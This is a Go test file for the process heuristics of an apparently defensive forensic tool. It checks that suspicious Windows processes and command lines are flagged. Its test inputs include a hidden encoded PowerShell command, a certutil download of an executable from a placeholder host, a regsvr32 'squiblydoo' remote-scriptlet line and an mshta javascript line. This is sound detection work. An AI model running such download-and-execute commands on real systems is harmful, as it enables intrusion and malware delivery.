package heuristics

import (
	"testing"

	"github.com/maxb1906/scelle/internal/timeline"
)

func TestProcessRules(t *testing.T) {
	cases := []struct {
		name string
		p    Process
		want timeline.Marking
	}{
		{"legit svchost", Process{Name: "svchost.exe", Path: `C:\Windows\System32\svchost.exe`, ParentName: "services.exe", ParentAlive: true, Signature: SigValid}, timeline.Info},
		{"svchost in temp", Process{Name: "svchost.exe", Path: `C:\Users\bob\AppData\Local\Temp\svchost.exe`, ParentName: "explorer.exe", ParentAlive: true}, timeline.Suspicious},
		{"svchost bad parent", Process{Name: "svchost.exe", Path: `C:\Windows\System32\svchost.exe`, ParentName: "cmd.exe", ParentAlive: true, Signature: SigValid}, timeline.Suspicious},
		{"word spawns powershell", Process{Name: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, ParentName: "WINWORD.EXE", ParentAlive: true, Signature: SigValid}, timeline.Suspicious},
		{"encoded ps", Process{Name: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, CommandLine: `powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA`, ParentName: "explorer.exe", ParentAlive: true, Signature: SigValid}, timeline.Suspicious},
		{"certutil url", Process{Name: "certutil.exe", Path: `C:\Windows\System32\certutil.exe`, CommandLine: `certutil -urlcache -split -f http://x/a.exe a.exe`, ParentAlive: true, Signature: SigValid}, timeline.Suspicious},
		{"unsigned appdata", Process{Name: "upd.exe", Path: `C:\Users\bob\AppData\Roaming\upd.exe`, Signature: SigUnsigned, ParentAlive: true}, timeline.Suspicious},
		{"signed appdata", Process{Name: "Teams.exe", Path: `C:\Users\bob\AppData\Local\Microsoft\Teams\Teams.exe`, Signature: SigValid, ParentAlive: true}, timeline.ToCheck},
		{"deleted image", Process{Name: "x.exe", Path: `C:\Program Files\x.exe`, ImageDeleted: true, ParentAlive: true}, timeline.Suspicious},
		{"orphan network", Process{Name: "agent.exe", Path: `C:\Program Files\a\agent.exe`, HasNetwork: true, Signature: SigValid}, timeline.ToCheck},
		{"lookalike", Process{Name: "scvhost.exe", Path: `C:\Windows\scvhost.exe`, ParentAlive: true}, timeline.Suspicious},
		{"plain program", Process{Name: "notepad.exe", Path: `C:\Windows\System32\notepad.exe`, CommandLine: "notepad.exe C:\\a.txt", ParentName: "explorer.exe", ParentAlive: true, Signature: SigValid}, timeline.Info},
	}
	for _, c := range cases {
		got := EvaluateProcess(c.p)
		m := got.Marking
		if m == "" {
			m = timeline.Info
		}
		if m != c.want {
			t.Errorf("%s: got %s (%v), want %s", c.name, m, got.Reasons, c.want)
		}
	}
}

func TestCommandLine(t *testing.T) {
	if CommandLine(`"C:\Program Files\App\app.exe" --update https://example.com`).Marking == timeline.Suspicious {
		t.Error("ordinary program with URL flagged")
	}
	if CommandLine(`mshta.exe javascript:alert(1)`).Marking != timeline.Suspicious {
		t.Error("mshta javascript not flagged")
	}
	if CommandLine(`regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll`).Marking != timeline.Suspicious {
		t.Error("squiblydoo not flagged")
	}
	if FirstToken(`"C:\a b\c.exe" -x`) != `C:\a b\c.exe` || FirstToken(`c.exe -x`) != "c.exe" {
		t.Error("firstToken")
	}
}
